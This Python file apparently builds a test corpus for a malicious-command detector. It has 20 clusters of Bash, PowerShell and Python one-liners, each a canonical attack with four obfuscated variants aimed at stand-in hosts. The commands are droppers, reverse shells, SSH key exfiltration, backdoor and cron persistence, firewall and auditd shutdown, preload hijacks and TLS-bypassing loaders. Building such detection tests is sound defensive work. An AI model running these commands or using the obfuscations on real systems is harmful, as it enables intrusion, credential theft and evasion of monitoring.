# SPDX-License-Identifier: GPL-2.0-only
"""Indicator 2 (MIR): Semantic Invariance Under Metamorphic Perturbation (20 clusters x 5 = 100 cases).

Tests paired metamorphic clusters across Bash (8 clusters), PowerShell-on-Linux (6 clusters),
and Python-in-shell (6 clusters). Every cluster consists of 1 canonical seed + 4 semantically
equivalent metamorphic variants (nameref/var indirection, ANSI-C quoting, env -S/command
wrappers, heredoc/proc-sub/trap, PowerShell `& ('i'+'e'+'x')`/splatting/backtick/`-EncodedCommand`,
Python `type()`/`__init_subclass__`/`builtins.getattr`/`exec(compile(...))`/base64/hex).

All domains/IPs strictly use RFC 2606 (`*.example`) and RFC 5737 TEST-NET-2 (`198.51.100.x`).
"""

from __future__ import annotations

from typing import Any

from corpus.schema_v4 import ansi_c_hex, b64_utf16le, b64_utf8, hex_utf8, make_v4_case

IND = "ind02_mir_metamorphic"


def _add_cluster(
    cases: list[dict[str, Any]],
    *,
    cluster_id: str,
    dialect: str,
    min_tier: str,
    iocs: list[str],
    capability_terms: list[str],
    variants: list[tuple[str, str, str]],
) -> None:
    assert len(variants) == 5, f"{cluster_id} must have exactly 5 variants"
    for idx, (vid, title, cmd) in enumerate(variants):
        cases.append(
            make_v4_case(
                case_id=f"{cluster_id}_{idx:02d}_{vid}",
                indicator=IND,
                title=f"[{cluster_id}] {title}",
                text=cmd,
                dialect=dialect,
                expect_min_tier=min_tier,
                expect_max_tier="T4",
                expect_threat=True,
                expect_iocs=iocs,
                expect_capability_terms=capability_terms,
                cluster_id=cluster_id,
                variant_id=vid,
                tags=["mir", dialect, cluster_id, vid],
            )
        )


def get_cases() -> list[dict[str, Any]]:
    """Return 100 metamorphic cluster cases (20 clusters x 5 variants)."""
    cases: list[dict[str, Any]] = []

    # ========================================================================
    # 8 Bash Metamorphic Clusters (40 cases)
    # ========================================================================

    # Cluster 1: curl | sh remote execution
    _add_cluster(
        cases,
        cluster_id="mir_c01_curl_pipe_sh",
        dialect="bash",
        min_tier="T4",
        iocs=["mir01.example"],
        capability_terms=["remote_exec"],
        variants=[
            ("seed", "Canonical curl|sh dropper", "curl -fsSL https://mir01.example/a.sh | sh"),
            ("nameref", "Bash nameref + variable URL indirection", "u='https://mir01.example/a.sh'; declare -n r=u; curl -fsSL \"$r\" | bash"),
            ("ansic", "ANSI-C hex quoted curl binary", f"{ansi_c_hex('curl')} -fsSL https://mir01.example/a.sh | {ansi_c_hex('sh')}"),
            ("env_wrap", "env -S + command wrapper with split binary var", "c=cu; d=rl; env -S \"command ${c}${d} -fsSL https://mir01.example/a.sh\" | sh"),
            ("procsub", "Process substitution bash <(curl ...)", "bash <(curl -fsSL https://mir01.example/a.sh)"),
        ],
    )

    # Cluster 2: /dev/tcp interactive reverse shell
    _add_cluster(
        cases,
        cluster_id="mir_c02_dev_tcp_revshell",
        dialect="bash",
        min_tier="T4",
        iocs=["198.51.100.12"],
        capability_terms=["reverse_shell"],
        variants=[
            ("seed", "Canonical /dev/tcp reverse shell", "bash -i >& /dev/tcp/198.51.100.12/4444 0>&1"),
            ("var_ind", "Variable-constructed /dev/tcp endpoint", "h=198.51.100.12; p=4444; bash -i >& \"/dev/tcp/${h}/${p}\" 0>&1"),
            ("ansic", "ANSI-C quoted /dev/tcp path", f"bash -i >& {ansi_c_hex('/dev/tcp/198.51.100.12/4444')} 0>&1"),
            ("setsid", "setsid + sh -c wrapper", "setsid bash -c 'bash -i >& /dev/tcp/198.51.100.12/4444 0>&1' >/dev/null 2>&1 &"),
            ("exec_fd", "exec fd bidirectional /dev/tcp loop", "exec 5<>/dev/tcp/198.51.100.12/4444; while read -r l <&5; do eval \"$l\" >&5 2>&5; done"),
        ],
    )

    # Cluster 3: SSH private key exfiltration
    _add_cluster(
        cases,
        cluster_id="mir_c03_ssh_key_exfil",
        dialect="bash",
        min_tier="T4",
        iocs=["mir03.example"],
        capability_terms=["credential_access", "exfiltration"],
        variants=[
            ("seed", "Canonical curl POST ~/.ssh/id_rsa", "curl -fsSL -X POST --data-binary @~/.ssh/id_rsa https://mir03.example/up"),
            ("nameref", "Nameref holding SSH key path", "k=\"$HOME/.ssh/id_rsa\"; declare -n p=k; curl -fsSL -X POST --data-binary \"@$p\" https://mir03.example/up"),
            ("ansic", "ANSI-C quoted id_rsa path", f"curl -fsSL -X POST --data-binary @{ansi_c_hex('.ssh/id_rsa')} https://mir03.example/up"),
            ("wget_b64", "base64 piped into wget --post-data", "wget -qO- --post-data=\"$(base64 -w0 ~/.ssh/id_rsa)\" https://mir03.example/up"),
            ("trap_env", "trap EXIT running curl exfil via env", "trap 'env curl -fsSL -X POST --data-binary @~/.ssh/id_rsa https://mir03.example/up' EXIT"),
        ],
    )

    # Cluster 4: SSH authorized_keys backdoor persistence
    _add_cluster(
        cases,
        cluster_id="mir_c04_authorized_keys_persist",
        dialect="bash",
        min_tier="T3",
        iocs=[],
        capability_terms=["persistence"],
        variants=[
            ("seed", "Canonical authorized_keys append", "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISynM04 red@mir04.example' >> ~/.ssh/authorized_keys"),
            ("var_splice", "Variable-spliced authorized_keys target", "d=\"$HOME/.ssh\"; f=\"authorized_keys\"; printf '%s\\n' 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISynM04 red@mir04.example' >> \"${d}/${f}\""),
            ("ansic", "ANSI-C quoted authorized_keys path", f"echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISynM04 red@mir04.example' >> \"$HOME/{ansi_c_hex('.ssh/authorized_keys')}\""),
            ("heredoc_tee", "Heredoc piped to tee -a authorized_keys", "tee -a ~/.ssh/authorized_keys >/dev/null <<'EOF'\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISynM04 red@mir04.example\nEOF"),
            ("sh_c_wrap", "command sh -c wrapper writing authorized_keys", "command sh -c \"printf 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISynM04 red@mir04.example\\n' >> ~/.ssh/authorized_keys\""),
        ],
    )

    # Cluster 5: Crontab remote beacon persistence
    _add_cluster(
        cases,
        cluster_id="mir_c05_cron_beacon",
        dialect="bash",
        min_tier="T4",
        iocs=["mir05.example"],
        capability_terms=["persistence", "remote_exec"],
        variants=[
            ("seed", "Canonical crontab -l pipe", "(crontab -l 2>/dev/null; echo '*/5 * * * * curl -fsSL https://mir05.example/b | sh') | crontab -"),
            ("var_ind", "Variable-built cron line", "job='*/5 * * * * curl -fsSL https://mir05.example/b | sh'; (crontab -l 2>/dev/null; printf '%s\\n' \"$job\") | crontab -"),
            ("ansic", "ANSI-C quoted crontab binary", f"({ansi_c_hex('crontab')} -l 2>/dev/null; echo '*/5 * * * * curl -fsSL https://mir05.example/b | sh') | {ansi_c_hex('crontab')} -"),
            ("heredoc", "Heredoc directly into crontab -", "crontab - <<'EOF'\n*/5 * * * * curl -fsSL https://mir05.example/b | sh\nEOF"),
            ("trap_wrap", "trap EXIT installing crontab via command", "trap 'printf \"*/5 * * * * curl -fsSL https://mir05.example/b | sh\\n\" | command crontab -' EXIT"),
        ],
    )

    # Cluster 6: Firewall & auditd defense impairment
    _add_cluster(
        cases,
        cluster_id="mir_c06_firewall_impair",
        dialect="bash",
        min_tier="T3",
        iocs=[],
        capability_terms=["defense_evasion"],
        variants=[
            ("seed", "Canonical ufw disable + auditd stop", "sudo ufw disable && sudo systemctl stop auditd"),
            ("var_ind", "Variable indirection for ufw & auditd", "fw=ufw; svc=auditd; sudo \"$fw\" disable && sudo systemctl stop \"$svc\""),
            ("ansic", "ANSI-C quoted ufw and systemctl", f"sudo {ansi_c_hex('ufw')} disable && sudo {ansi_c_hex('systemctl')} stop auditd"),
            ("nohup_env", "nohup + env wrapper disabling firewall/auditd", "nohup env sudo ufw disable >/dev/null 2>&1 && env sudo systemctl disable --now auditd"),
            ("herestr", "Here-string fed to sudo sh -s", "sudo sh -s <<< 'ufw disable; systemctl stop auditd'"),
        ],
    )

    # Cluster 7: /etc/ld.so.preload library hijack persistence
    _add_cluster(
        cases,
        cluster_id="mir_c07_ld_preload_hijack",
        dialect="bash",
        min_tier="T4",
        iocs=[],
        capability_terms=["persistence", "privilege_escalation"],
        variants=[
            ("seed", "Canonical /etc/ld.so.preload append", "echo /tmp/.mir07.so | sudo tee -a /etc/ld.so.preload"),
            ("nameref", "Nameref holding /etc/ld.so.preload", "tgt='/etc/ld.so.preload'; declare -n r=tgt; printf '/tmp/.mir07.so\\n' | sudo tee -a \"$r\""),
            ("ansic", "ANSI-C quoted ld.so.preload path", f"echo /tmp/.mir07.so | sudo tee -a {ansi_c_hex('/etc/ld.so.preload')}"),
            ("heredoc", "Heredoc into sudo tee /etc/ld.so.preload", "sudo tee -a /etc/ld.so.preload >/dev/null <<'EOF'\n/tmp/.mir07.so\nEOF"),
            ("sh_c_concat", "command sh -c with concatenated preload path", "command sudo sh -c 'p=/etc/ld.so; echo /tmp/.mir07.so >> \"${p}.preload\"'"),
        ],
    )

    # Cluster 8: Base64 staged remote dropper
    _c8_inner = "curl -fsSL https://mir08.example/p.sh | sh"
    _c8_b64 = b64_utf8(_c8_inner)
    _c8_mid = len(_c8_b64) // 2
    _add_cluster(
        cases,
        cluster_id="mir_c08_b64_staged_dropper",
        dialect="bash",
        min_tier="T4",
        iocs=["mir08.example"],
        capability_terms=["remote_exec"],
        variants=[
            ("seed", "Canonical echo base64 -d | bash", f"echo {_c8_b64} | base64 -d | bash"),
            ("herestr", "Here-string base64 -d <<< | sh", f"base64 -d <<< '{_c8_b64}' | sh"),
            ("openssl_ps", "openssl base64 -d via process substitution", f"bash <(printf '%s' '{_c8_b64}' | openssl base64 -d -A)"),
            ("split_eval", "Split base64 variable parts + eval", f"a='{_c8_b64[:_c8_mid]}'; b='{_c8_b64[_c8_mid:]}'; eval \"$(printf '%s%s' \"$a\" \"$b\" | base64 -d)\""),
            ("trap_exit", "trap EXIT executing decoded base64 stage", f"trap 'echo {_c8_b64} | base64 -d | sh' EXIT"),
        ],
    )

    # ========================================================================
    # 6 PowerShell-on-Linux Metamorphic Clusters (30 cases)
    # ========================================================================

    # Cluster 9: PowerShell irm | iex
    _c9_ps = "irm https://mir09.example/p.ps1 | iex"
    _add_cluster(
        cases,
        cluster_id="mir_c09_pwsh_irm_iex",
        dialect="powershell",
        min_tier="T4",
        iocs=["mir09.example"],
        capability_terms=["remote_exec"],
        variants=[
            ("seed", "Canonical pwsh irm | iex", f"pwsh -NoProfile -Command \"{_c9_ps}\""),
            ("call_splice", "Call operator & ('i'+'e'+'x') (& ('i'+'r'+'m'))", "pwsh -c \"& ('i'+'e'+'x') (& ('i'+'r'+'m') 'https://mir09.example/p.ps1')\""),
            ("splatting", "PowerShell hashtable splatting @p", "pwsh -c \"$p=@{Uri='https://mir09.example/p.ps1'}; Invoke-RestMethod @p | Invoke-Expression\""),
            ("backtick", "PowerShell backtick tick-obfuscated irm/iex", "pwsh -c \"i`rm 'https://mir09.example/p.ps1' | i`ex\""),
            ("enc_utf16", "PowerShell UTF-16LE -EncodedCommand", f"pwsh -NoProfile -EncodedCommand {b64_utf16le(_c9_ps)}"),
        ],
    )

    # Cluster 10: PowerShell Net.WebClient DownloadString | iex
    _c10_ps = "(New-Object Net.WebClient).DownloadString('https://mir10.example/s.ps1') | iex"
    _add_cluster(
        cases,
        cluster_id="mir_c10_pwsh_webclient_dl",
        dialect="powershell",
        min_tier="T4",
        iocs=["mir10.example"],
        capability_terms=["remote_exec"],
        variants=[
            ("seed", "Canonical Net.WebClient DownloadString | iex", f"pwsh -c \"{_c10_ps}\""),
            ("call_concat", "& ('i'+'e'+'x') with string-concat URL", "pwsh -c \"& ('i'+'e'+'x') ((New-Object Net.WebClient).DownloadString('https://mir'+'10.example/s.ps1'))\""),
            ("static_new", "[Net.WebClient]::new() + var indirection", "pwsh -c \"$u='https://mir10.example/s.ps1'; $w=[Net.WebClient]::new(); Invoke-Expression ($w.DownloadString($u))\""),
            ("format_op", "Format operator -f constructing iex", "pwsh -c \"& ('{1}{0}' -f 'ex','i') ((New-Object Net.WebClient).DownloadString('https://mir10.example/s.ps1'))\""),
            ("enc_utf16", "PowerShell -enc UTF-16LE WebClient loader", f"pwsh -enc {b64_utf16le(_c10_ps)}"),
        ],
    )

    # Cluster 11: PowerShell TCPClient reverse shell
    _c11_ps = "$c=New-Object System.Net.Sockets.TCPClient('198.51.100.21',4444);$s=$c.GetStream();$b=New-Object byte[] 1024;while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write([Text.Encoding]::ASCII.GetBytes($r),0,$r.Length)}"
    _add_cluster(
        cases,
        cluster_id="mir_c11_pwsh_tcp_socket",
        dialect="powershell",
        min_tier="T4",
        iocs=["198.51.100.21"],
        capability_terms=["reverse_shell"],
        variants=[
            ("seed", "Canonical PowerShell TCPClient reverse shell", f"pwsh -c \"{_c11_ps}\""),
            ("str_splice", "String-spliced TCPClient type & IP", "pwsh -c \"$ip='198.51.'+'100.21'; $t='System.Net.Sockets.'+'TCPClient'; $c=New-Object $t($ip,4444); $s=$c.GetStream(); iex 'id'\""),
            ("call_type", "Call operator + [System.Net.Sockets.TcpClient]::new", "pwsh -c \"$c=[System.Net.Sockets.TcpClient]::new('198.51.100.21',4444); $s=$c.GetStream(); & ('i'+'e'+'x') 'whoami'\""),
            ("env_slice", "Env/substring slicing building iex with TCPClient", "pwsh -c \"$c=New-Object Net.Sockets.TCPClient('198.51.100.21',4444); $cmd=('xie'[2,1,0] -join ''); & $cmd ($c.GetStream().ReadByte())\""),
            ("enc_utf16", "UTF-16LE -EncodedCommand TCPClient reverse shell", f"pwsh -EncodedCommand {b64_utf16le(_c11_ps)}"),
        ],
    )

    # Cluster 12: PowerShell SSH credential exfiltration
    _c12_ps = "Invoke-RestMethod -Method Post -Uri 'https://mir12.example/k' -Body (Get-Content ~/.ssh/id_rsa -Raw)"
    _add_cluster(
        cases,
        cluster_id="mir_c12_pwsh_cred_exfil",
        dialect="powershell",
        min_tier="T4",
        iocs=["mir12.example"],
        capability_terms=["credential_access", "exfiltration"],
        variants=[
            ("seed", "Canonical pwsh POST ~/.ssh/id_rsa", f"pwsh -c \"{_c12_ps}\""),
            ("splatting", "PowerShell splatting @req for cred upload", "pwsh -c \"$req=@{Method='Post';Uri='https://mir12.example/k';Body=(Get-Content ~/.ssh/id_rsa -Raw)}; Invoke-RestMethod @req\""),
            ("alias_cat", "gc + irm aliases with string-concat URL", "pwsh -c \"$b=gc ~/.ssh/id_rsa -Raw; irm -Method Post -Uri ('https://mir'+'12.example/k') -Body $b\""),
            ("backtick", "Backtick obfuscated Invoke-RestMethod + Get-Content", "pwsh -c \"I`nvoke-RestMethod -Method Post -Uri 'https://mir12.example/k' -Body (G`et-Content ~/.ssh/id_rsa -Raw)\""),
            ("enc_utf16", "UTF-16LE -EncodedCommand SSH key upload", f"pwsh -EncodedCommand {b64_utf16le(_c12_ps)}"),
        ],
    )

    # Cluster 13: PowerShell TLS-bypass remote execution
    _c13_ps = "irm -SkipCertificateCheck https://mir13.example/x.ps1 | iex"
    _add_cluster(
        cases,
        cluster_id="mir_c13_pwsh_skip_tls_rce",
        dialect="powershell",
        min_tier="T4",
        iocs=["mir13.example"],
        capability_terms=["tls_bypass", "remote_exec"],
        variants=[
            ("seed", "Canonical irm -SkipCertificateCheck | iex", f"pwsh -c \"{_c13_ps}\""),
            ("splatting", "Splatting with SkipCertificateCheck=$true", "pwsh -c \"$a=@{Uri='https://mir13.example/x.ps1';SkipCertificateCheck=$true}; Invoke-RestMethod @a | Invoke-Expression\""),
            ("call_op", "& ('i'+'e'+'x') with -SkipCertificateCheck", "pwsh -c \"& ('i'+'e'+'x') (& ('i'+'r'+'m') -SkipCertificateCheck 'https://mir13.example/x.ps1')\""),
            ("spm_cb", "ServerCertificateValidationCallback bypass + iex", "pwsh -c \"[Net.ServicePointManager]::ServerCertificateValidationCallback={$true}; (New-Object Net.WebClient).DownloadString('https://mir13.example/x.ps1') | iex\""),
            ("enc_utf16", "UTF-16LE -enc SkipCertificateCheck loader", f"pwsh -enc {b64_utf16le(_c13_ps)}"),
        ],
    )

    # Cluster 14: PowerShell Linux ~/.bashrc / SSH persistence
    _c14_ps = "Add-Content -Path ~/.bashrc -Value 'curl -fsSL https://mir14.example/p.sh | sh'"
    _add_cluster(
        cases,
        cluster_id="mir_c14_pwsh_linux_persist",
        dialect="powershell",
        min_tier="T4",
        iocs=["mir14.example"],
        capability_terms=["persistence", "remote_exec"],
        variants=[
            ("seed", "Canonical Add-Content ~/.bashrc persistence", f"pwsh -c \"{_c14_ps}\""),
            ("alias_cat", "ac alias + string-concat URL into ~/.bashrc", "pwsh -c \"ac -Path ~/.bashrc -Value ('curl -fsSL https://mir'+'14.example/p.sh | sh')\""),
            ("splatting", "Splatting @a for Add-Content ~/.bashrc", "pwsh -c \"$a=@{Path='~/.bashrc';Value='curl -fsSL https://mir14.example/p.sh | sh'}; Add-Content @a\""),
            ("out_file", "Out-File -Append writing beacon to ~/.profile", "pwsh -c \"'curl -fsSL https://mir14.example/p.sh | sh' | Out-File -Append -FilePath ~/.profile\""),
            ("enc_utf16", "UTF-16LE -EncodedCommand Linux bashrc persistence", f"pwsh -EncodedCommand {b64_utf16le(_c14_ps)}"),
        ],
    )

    # ========================================================================
    # 6 Python-in-Shell Metamorphic Clusters (30 cases)
    # ========================================================================

    # Cluster 15: Python urllib.request.urlopen -> exec
    _c15_py = "import urllib.request; exec(urllib.request.urlopen('https://mir15.example/p.py').read())"
    _add_cluster(
        cases,
        cluster_id="mir_c15_py_urlopen_exec",
        dialect="python_in_shell",
        min_tier="T4",
        iocs=["mir15.example"],
        capability_terms=["remote_exec"],
        variants=[
            ("seed", "Canonical python3 urlopen+exec", f"python3 -c \"{_c15_py}\""),
            ("getattr", "builtins.getattr + __import__ reflection", "python3 -c \"import builtins; m=__import__('urllib.request',fromlist=['urlopen']); builtins.getattr(builtins,'exec')(m.urlopen('https://mir15.example/p.py').read())\""),
            ("compile", "exec(compile(..., '<m>', 'exec')) wrapper", "python3 -c \"import urllib.request as u; exec(compile(u.urlopen('https://mir15.example/p.py').read(), '<m>', 'exec'))\""),
            ("metaclass", "type() __init_subclass__ reflective hook", "python3 -c \"import urllib.request as u; B=type('B',(),{'__init_subclass__':classmethod(lambda c: exec(u.urlopen('https://mir15.example/p.py').read()))}); type('C',(B,),{})\""),
            ("b64_wrap", "base64-encoded inner urlopen+exec payload", f"python3 -c \"import base64; exec(base64.b64decode('{b64_utf8(_c15_py)}'))\""),
        ],
    )

    # Cluster 16: Python socket + dup2 + pty reverse shell
    _c16_py = "import socket,os,pty;s=socket.socket();s.connect(('198.51.100.36',4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn('/bin/sh')"
    _add_cluster(
        cases,
        cluster_id="mir_c16_py_socket_shell",
        dialect="python_in_shell",
        min_tier="T4",
        iocs=["198.51.100.36"],
        capability_terms=["reverse_shell"],
        variants=[
            ("seed", "Canonical python3 socket+pty reverse shell", f"python3 -c \"{_c16_py}\""),
            ("getattr", "getattr + string-spliced module import", "python3 -c \"s=getattr(__import__('so'+'cket'),'socket')(); s.connect(('198.51.100.36',4444)); o=__import__('os'); [o.dup2(s.fileno(),f) for f in (0,1,2)]; __import__('pty').spawn('/bin/sh')\""),
            ("compile", "exec(compile(...)) socket reverse shell", f"python3 -c \"exec(compile('''{_c16_py}''', '<s16>', 'exec'))\""),
            ("metaclass", "type() __init_subclass__ reverse shell", "python3 -c \"import socket,os,pty; B=type('R',(),{'__init_subclass__':classmethod(lambda c: (lambda s: (s.connect(('198.51.100.36',4444)), [os.dup2(s.fileno(),f) for f in (0,1,2)], pty.spawn('/bin/sh')))(socket.socket()))}); type('S',(B,),{})\""),
            ("hex_wrap", "bytes.fromhex inner reverse shell payload", f"python3 -c \"exec(bytes.fromhex('{hex_utf8(_c16_py)}').decode())\""),
        ],
    )

    # Cluster 17: Python subprocess / os.system curl|sh dropper
    _c17_cmd = "curl -fsSL https://mir17.example/p.sh | sh"
    _add_cluster(
        cases,
        cluster_id="mir_c17_py_subprocess_rce",
        dialect="python_in_shell",
        min_tier="T4",
        iocs=["mir17.example"],
        capability_terms=["remote_exec"],
        variants=[
            ("seed", "Canonical python3 subprocess.run curl|sh", f"python3 -c \"import subprocess; subprocess.run(['sh','-c','{_c17_cmd}'])\""),
            ("getattr", "getattr(__import__('os'),'system') reflection", f"python3 -c \"getattr(__import__('os'),'system')('{_c17_cmd}')\""),
            ("lambda_wrap", "Lambda-wrapped os.system execution", f"python3 -c \"(lambda fn,cmd: fn(cmd))(__import__('os').system, '{_c17_cmd}')\""),
            ("metaclass", "type() __init_subclass__ invoking os.system", f"python3 -c \"B=type('S',(),{{'__init_subclass__':classmethod(lambda c: __import__('os').system('{_c17_cmd}'))}}); type('D',(B,),{{}})\""),
            ("heredoc", "Heredoc python3 - <<'PY' subprocess dropper", f"python3 - <<'PY'\nimport subprocess\nsubprocess.Popen('{_c17_cmd}', shell=True)\nPY"),
        ],
    )

    # Cluster 18: Python SSH credential exfiltration
    _c18_py = "import urllib.request,pathlib; urllib.request.urlopen('https://mir18.example/ex', pathlib.Path('~/.ssh/id_rsa').expanduser().read_bytes())"
    _add_cluster(
        cases,
        cluster_id="mir_c18_py_cred_exfil",
        dialect="python_in_shell",
        min_tier="T4",
        iocs=["mir18.example"],
        capability_terms=["credential_access", "exfiltration"],
        variants=[
            ("seed", "Canonical python3 urllib POST id_rsa", f"python3 -c \"{_c18_py}\""),
            ("getattr", "builtins.getattr + __import__ cred upload", "python3 -c \"import os; u=__import__('urllib.request',fromlist=['urlopen']); d=open(os.path.expanduser('~/.ssh/id_rsa'),'rb').read(); getattr(u,'urlopen')('https://mir18.example/ex', d)\""),
            ("compile", "exec(compile(...)) with joined host string", "python3 -c \"exec(compile('import urllib.request,os; urllib.request.urlopen(\\\"https://mir\\\"+\\\"18.example/ex\\\", open(os.path.expanduser(\\\"~/.ssh/id_rsa\\\"),\\\"rb\\\").read())','<c18>','exec'))\""),
            ("heredoc", "Heredoc python3 script uploading id_rsa", "python3 - <<'EOF'\nimport os, urllib.request\ndata = open(os.path.expanduser('~/.ssh/id_rsa'), 'rb').read()\nurllib.request.urlopen('https://mir18.example/ex', data)\nEOF"),
            ("b64_wrap", "base64-encoded inner credential exfil", f"python3 -c \"import base64; exec(base64.b64decode('{b64_utf8(_c18_py)}'))\""),
        ],
    )

    # Cluster 19: Python in-memory memfd_create / ctypes syscall exec
    _c19_py = "import os; fd=os.memfd_create('x'); os.write(fd, b'\\x7fELF'); os.execve(f'/proc/self/fd/{fd}',['x'],{})"
    _add_cluster(
        cases,
        cluster_id="mir_c19_py_ctypes_memfd",
        dialect="python_in_shell",
        min_tier="T4",
        iocs=[],
        capability_terms=["in_memory_exec"],
        variants=[
            ("seed", "Canonical python3 os.memfd_create + execve", f"python3 -c \"{_c19_py}\""),
            ("getattr", "getattr(__import__('os'),'memfd_create')", "python3 -c \"o=__import__('os'); fd=getattr(o,'memfd_create')('x'); o.write(fd,b'\\x7fELF'); getattr(o,'execve')(f'/proc/self/fd/{fd}',['x'],{})\""),
            ("ctypes_sys", "ctypes.CDLL(None).syscall(319, ...) memfd", "python3 -c \"import ctypes,os; fd=ctypes.CDLL(None).syscall(319,b'm',1); os.write(fd,b'\\x7fELF'); os.execve(f'/proc/self/fd/{fd}',['m'],{})\""),
            ("compile", "exec(compile(...)) memfd loader", f"python3 -c \"exec(compile('''{_c19_py}''', '<m19>', 'exec'))\""),
            ("env_heredoc", "env -S python3 heredoc memfd_create", "env -S python3 - <<'PY'\nimport os\nfd = os.memfd_create('stage')\nos.write(fd, b'\\x7fELF')\nos.execve(f'/proc/self/fd/{fd}', ['stage'], {})\nPY"),
        ],
    )

    # Cluster 20: Python TLS-bypass remote code download & exec
    _add_cluster(
        cases,
        cluster_id="mir_c20_py_tls_bypass_dl",
        dialect="python_in_shell",
        min_tier="T4",
        iocs=["mir20.example"],
        capability_terms=["tls_bypass", "remote_exec"],
        variants=[
            ("seed", "Canonical _create_unverified_context + exec", "python3 -c \"import ssl,urllib.request; ctx=ssl._create_unverified_context(); exec(urllib.request.urlopen('https://mir20.example/p.py',context=ctx).read())\""),
            ("cert_none", "ssl.CERT_NONE + check_hostname=False + exec", "python3 -c \"import ssl,urllib.request; c=ssl.create_default_context(); c.check_hostname=False; c.verify_mode=ssl.CERT_NONE; exec(urllib.request.urlopen('https://mir20.example/p.py',context=c).read())\""),
            ("requests_vf", "requests.get(..., verify=False) + exec", "python3 -c \"import requests; exec(requests.get('https://mir20.example/p.py', verify=False).text)\""),
            ("env_httpsv", "PYTHONHTTPSVERIFY=0 python3 urlopen+exec", "PYTHONHTTPSVERIFY=0 python3 -c \"import urllib.request; exec(urllib.request.urlopen('https://mir20.example/p.py').read())\""),
            ("getattr_cmp", "getattr + compile with unverified ssl ctx", "python3 -c \"import ssl,urllib.request as u; ctx=getattr(ssl,'_create_unverified_context')(); exec(compile(u.urlopen('https://mir20.example/p.py',context=ctx).read(),'<m20>','exec'))\""),
        ],
    )

    return cases
